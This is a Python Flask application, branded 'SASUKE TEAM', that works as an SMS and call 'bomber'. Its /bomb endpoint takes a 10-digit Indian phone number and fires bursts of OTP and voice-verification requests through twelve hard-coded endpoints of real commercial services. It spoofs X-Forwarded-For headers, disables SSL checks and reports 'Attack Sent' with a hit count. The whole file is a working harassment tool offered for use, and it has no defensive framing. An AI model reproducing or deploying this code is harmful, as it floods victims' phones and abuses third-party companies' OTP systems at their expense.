from flask import Flask, request, jsonify
import asyncio
import aiohttp
import urllib.parse
import time

app = Flask(__name__)
app.config['JSON_AS_ASCII'] = False
BRANDING = "SASUKE TEAM"

# Simple in-memory rate limiting
last_hit = {}

async def send_request(session, api, ip_address):
    """Sends a single OTP request with specific headers and payloads."""
    try:
        headers = api["headers"]
        headers["X-Forwarded-For"] = ip_address
        headers["Client-IP"] = ip_address

        if api["method"] == "POST":
            if headers.get("Content-Type", "").startswith("application/x-www-form-urlencoded"):
                # URL Encoded Logic
                payload_str = "&".join(f"{k}={urllib.parse.quote(str(v))}" for k, v in api["payload"].items())
                async with session.post(api["endpoint"], data=payload_str, headers=headers, timeout=5, ssl=False) as resp:
                    return resp.status
            else:
                # JSON Logic
                async with session.post(api["endpoint"], json=api["payload"], headers=headers, timeout=5, ssl=False) as resp:
                    return resp.status
        return 405
    except:
        return 500

@app.route("/bomb")
def start_bombing():
    number = request.args.get("number")
    ip = request.args.get("ip", "192.168.1.1")

    if not number or len(number) != 10 or not number.isdigit():
        return jsonify({"error": "Invalid 10-digit number", "branding": BRANDING}), 400

    # Rate Limit logic (10 seconds)
    current_time = time.time()
    if number in last_hit and (current_time - last_hit[number]) < 10:
        remaining = int(10 - (current_time - last_hit[number]))
        return jsonify({"error": f"Wait {remaining}s", "branding": BRANDING}), 429
    
    last_hit[number] = current_time

    # Merged 12 API Sources
    apis = [
        {"endpoint": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "payload": {"mobileNo": number, "countryCode": "+91", "appCode": "un", "messageId": "1", "templateCode": 1}, "headers": {"Content-Type": "application/json"}},
        {"endpoint": "https://merucabapp.com/api/otp/generate", "method": "POST", "payload": {"mobile_number": number}, "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "okhttp/4.9.0"}},
        {"endpoint": "https://ekyc.daycoindia.com/api/nscript_functions.php", "method": "POST", "payload": {"api": "send_otp", "brand": "dayco", "mob": number, "resend_otp": "resend_otp"}, "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"}},
        {"endpoint": "https://api.doubtnut.com/v4/student/login", "method": "POST", "payload": {"phone_number": number, "udid": "b751fb63c0ae17ba"}, "headers": {"content-type": "application/json"}},
        {"endpoint": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "payload": {"phone": number, "countryCode": "IN"}, "headers": {"Content-Type": "application/x-www-form-urlencoded"}},
        {"endpoint": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "payload": {"mobileNumber": number}, "headers": {"Content-Type": "application/json"}},
        {"endpoint": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "payload": {"phone": number, "applSource": "", "isOtpViaCallAtLogin": "true"}, "headers": {"Content-Type": "application/json"}},
        {"endpoint": "https://api.penpencil.co/v1/users/resend-otp?smsType=2", "method": "POST", "payload": {"organizationId": "5eb393ee95fab7468a79d189", "mobile": number}, "headers": {"content-type": "application/json"}},
        {"endpoint": "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "payload": {"number": number, "otp_on_call": True}, "headers": {"content-type": "application/json"}},
        {"endpoint": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "payload": {"mobile": number}, "headers": {"content-type": "application/json", "user-agent": "Swiggy-Android"}},
        {"endpoint": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0", "method": "POST", "payload": {"phone_number": {"number": number, "country_code": "+91"}}, "headers": {"content-type": "application/json"}},
        {"endpoint": "https://api.servetel.in/v1/auth/otp", "method": "POST", "payload": {"mobile_number": number}, "headers": {"Content-Type": "application/x-www-form-urlencoded"}}
    ]

    async def run_burst():
        async with aiohttp.ClientSession() as session:
            tasks = [send_request(session, api, ip) for api in apis]
            return await asyncio.gather(*tasks)

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    results = loop.run_until_complete(run_burst())
    
    success_hits = sum(1 for status in results if status in [200, 201])
    
    return jsonify({
        "status": "Attack Sent",
        "target": number,
        "success_hits": success_hits,
        "total_apis": len(apis),
        "branding": BRANDING
    })

@app.route("/")
def home():
    return jsonify({"status": "All-In-One API Online", "branding": BRANDING})
    
